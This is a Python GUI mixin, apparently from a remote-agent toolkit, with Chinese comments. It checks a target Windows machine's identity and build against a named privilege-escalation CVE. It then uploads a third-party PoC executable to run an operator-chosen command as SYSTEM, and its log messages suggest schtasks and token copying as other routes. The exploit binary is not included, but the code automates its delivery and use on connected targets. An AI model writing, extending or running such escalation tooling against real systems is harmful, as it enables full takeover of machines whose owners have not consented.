# -*- coding: utf-8 -*-
"""「提权至 SYSTEM」的界面部分：身份自检 + 用 PoC 以 SYSTEM 执行一条命令。

为什么做成 mixin（与 probeui 同一种做法）：AgentPanel 的装配代码已经够长，提权只是它的
一个能力；这些方法只碰 panel 的公开成员（_view / alog / ask / log），不涉及其它状态，
单独放一个文件后两边都能一屏读完。

两条流程：

    elev_check()   只读：身份 / 管理员 / SYSTEM / 构建号 → CVE-2026-69451 判定 + 路线建议
    elev_run()     动手：上传 fastprox_eop.exe → 以 SYSTEM 执行一条命令 → 读回输出

第二条依赖第三方 PoC（本仓库不内置），路径由 config.agent.PAYLOAD_DIR 决定；找不到时
只写日志、不弹对话框 —— 自动化场景里一个阻塞的对话框比一句提示难查得多。
"""
from __future__ import annotations

import os

from oseasy_toolkit.config import agent as AGENT
from oseasy_toolkit.domain import win_build as WB
from oseasy_toolkit.features.agent import elevate as ELEV


class ElevMixin(object):
    """提权自检与 SYSTEM 执行。"""

    # ------------------------------------------------------------ 自检
    def elev_check(self):
        """读一次身份与构建号，判定 CVE-2026-69451，并说明可用的提权路线。

        只读：不发任何修改类命令。结论全部落到会话日志（也可在 9030 页翻到）。
        """
        view = self._view
        if view is None:
            return
        agent = view.agent
        if agent is None:
            self.log.log("提权自检：当前目标未连接", "warn")
            return
        self.alog("提权自检：读取身份与构建号…", "info")
        view.run(agent.elev, on_done=self._elev_done,
                 on_error=lambda exc: self.alog("提权自检失败：%s" % exc, "err"))

    def _elev_done(self, info):
        info = info or {}
        ident = info.get("ident") or "?"
        self.alog("身份 %s · 管理员 %s · SYSTEM %s · 构建 %s"
                  % (ident, "是" if info.get("admin") else "否",
                     "是" if info.get("system") else "否",
                     info.get("version") or "?"), "info")
        build, rev = WB.parse_version(info.get("version") or "")
        result = WB.status(build, rev)
        self.alog(WB.describe(result), "warn" if result.get("affected") else "info")
        if info.get("system"):
            self.alog("已经是 SYSTEM：提权无需动作", "done")
        elif info.get("admin"):
            self.alog("当前是管理员但不是 SYSTEM：可以直接用 PoC 提权（点「SYSTEM 执行」），"
                      "或用 schtasks→SYSTEM / 复制 SYSTEM 令牌，都不需要漏洞", "info")
        else:
            self.alog("当前是普通用户：这正是 %s 的适用场景（标准用户 → SYSTEM），"
                      "点「SYSTEM 执行」即可；前提是 PoC 在 %s 下且目标未打补丁"
                      % (WB.CVE_2026_69451, AGENT.PAYLOAD_DIR), "warn")

    # ------------------------------------------------------- SYSTEM 执行
    def elev_run(self):
        """上传 PoC 并以 SYSTEM 执行一条命令（默认 whoami），结果写会话日志。"""
        view = self._view
        if view is None or view.agent is None:
            self.log.log("SYSTEM 执行：当前目标未连接", "warn")
            return
        poc = ELEV.find_poc()
        if not poc:
            self.alog("没找到 %s：把它放到 %s/（或设环境变量 OSEASY_POC_FASTPROX）再点一次"
                      % (AGENT.FASTPROX_POC, AGENT.PAYLOAD_DIR), "warn")
            return
        cmd = self.ask("以 SYSTEM 执行", "要在目标机以 SYSTEM 执行的命令",
                       initial=AGENT.ELEV_DEFAULT_CMD)
        if not cmd or not cmd.strip():
            return
        cmd = cmd.strip()
        self.alog("准备上传 %s（%s 字节），并以 SYSTEM 执行：%s"
                  % (os.path.basename(poc), os.path.getsize(poc), cmd), "info")
        agent = view.agent
        view.run(lambda: ELEV.elevate(agent, poc, cmd),
                 on_done=self._elev_ran,
                 on_error=lambda exc: self.alog("SYSTEM 执行失败：%s" % exc, "err"))

    def _elev_ran(self, result):
        result = result or {}
        text = (result.get("output") or "").strip()
        if result.get("ok"):
            self.alog("提权成功：命令已在 SYSTEM 身份下执行", "done")
        else:
            self.alog("PoC 执行了，但输出里没有 SYSTEM —— 目标可能已打补丁（见构建号判定），"
                      "或 PoC 参数不对", "warn")
        for line in text.splitlines()[:20]:
            self.alog("  " + line, "dim")


__all__ = ["ElevMixin"]
